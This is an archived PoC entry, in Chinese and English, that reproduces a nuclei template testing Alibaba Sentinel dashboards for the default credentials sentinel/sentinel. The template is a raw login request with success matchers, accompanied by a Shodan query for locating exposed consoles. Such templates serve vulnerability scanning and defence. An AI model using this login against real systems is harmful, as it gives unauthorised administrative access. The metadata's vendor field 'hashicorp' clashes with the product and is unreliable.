---
title: 'sentinel-default-login: Alibaba Sentinel - Default Login'
cve: ''
severity: 高危
type: ''
vendor: hashicorp
product: Alibaba Sentinel
published: '2026-07-31'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/alibaba/sentinel-default-login.yaml
biupoc_url: https://poc.biu.life/ti/pDNRTg6ijVupKJevV5jjHPCH3rLv9IW2UZ7exCYQuMMGxKZZpRPyu3QKxv4IrHhmAblaOYBPuR7suzl4XThLpjobKhqm
references:
- https://github.com/alibaba/Sentinel/wiki/%E6%8E%A7%E5%88%B6%E5%8F%B0
- https://github.com/alibaba/Sentinel/blob/master/sentinel-dashboard/src/main/resources/application.properties
- https://developer.aliyun.com/ask/575519
- https://hub.docker.com/r/leifengyang/sentinel
- https://cn-sec.com/archives/3974547.html
- https://cloud.tencent.com/developer/article/1634056
- https://juejin.cn/post/7077812141562003470
- https://www.jboot.com.cn/docs/sentinel.html
- https://hub.docker.com/r/foxiswho/sentinel
- https://hub.docker.com/r/keygood/sentinel
- https://www.mo4tech.com/spring-cloud-alibaba-series-v-sentinel-to-achieve-service-flow-limitation-downgrade.html
- https://github.com/alibaba/Sentinel/wiki/FAQ
- https://www.laitimes.com/zh/article/2fvpa_2saco.html
---

# sentinel-default-login: Alibaba Sentinel - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pDNRTg6ijVupKJevV5jjHPCH3rLv9IW2UZ7exCYQuMMGxKZZpRPyu3QKxv4IrHhmAblaOYBPuR7suzl4XThLpjobKhqm) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba Sentinel
- **收录日期**：2026-07-31
- **PoC 状态**：Public

## 描述

Alibaba Sentinel versions 1.6.0 and later may expose a basic login interface with default credentials sentinel/sentinel. This template checks for that default login behavior on affected versions.

## PoC

```yaml
id: sentinel-default-login

info:
  name: Alibaba Sentinel - Default Login
  author: wujiecong
  severity: high
  description: |
    Alibaba Sentinel versions 1.6.0 and later may expose a basic login interface with default credentials sentinel/sentinel. This template checks for that default login behavior on affected versions.
  reference:
    - https://github.com/alibaba/sentinel
    - https://www.cnvd.org.cn/flaw/show/CNVD-2021-35876
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N
    cvss-score: 8.8
    cwe-id: CWE-522
  metadata:
    max-request: 1
    verified: true
    shodan-query: http.html:"Sentinel 控制台"
  tags: alibaba,sentinel,default-login,vuln

http:
  - raw:
      - |
        POST /auth/login?password={{password}}&username={{username}} HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json, text/plain, */*
        Content-Length: 0

    attack: pitchfork
    payloads:
      username:
        - sentinel
      password:
        - sentinel

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - '"success":true'
          - '"superUser":true'
          - '"loginName":"sentinel"'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'
# digest: 4b0a00483046022100b47a09c080eff8967120e8625fc932623ea16f458e5cec23d93e0e921f5485f0022100c61e36a977b4854fbddec142c2d73f1c7c744e774e16378497802b08c4ec850f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sentinel-default-login-alibaba-sentinel-default-login.yaml`](../../pocs/2026/2026_sentinel-default-login-alibaba-sentinel-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/alibaba/sentinel-default-login.yaml
- https://github.com/alibaba/Sentinel/wiki/%E6%8E%A7%E5%88%B6%E5%8F%B0
- https://github.com/alibaba/Sentinel/blob/master/sentinel-dashboard/src/main/resources/application.properties
- https://developer.aliyun.com/ask/575519
- https://hub.docker.com/r/leifengyang/sentinel
- https://cn-sec.com/archives/3974547.html
- https://cloud.tencent.com/developer/article/1634056
- https://juejin.cn/post/7077812141562003470
- https://www.jboot.com.cn/docs/sentinel.html
- https://hub.docker.com/r/foxiswho/sentinel
- https://hub.docker.com/r/keygood/sentinel
- https://www.mo4tech.com/spring-cloud-alibaba-series-v-sentinel-to-achieve-service-flow-limitation-downgrade.html
- https://github.com/alibaba/Sentinel/wiki/FAQ
- https://www.laitimes.com/zh/article/2fvpa_2saco.html
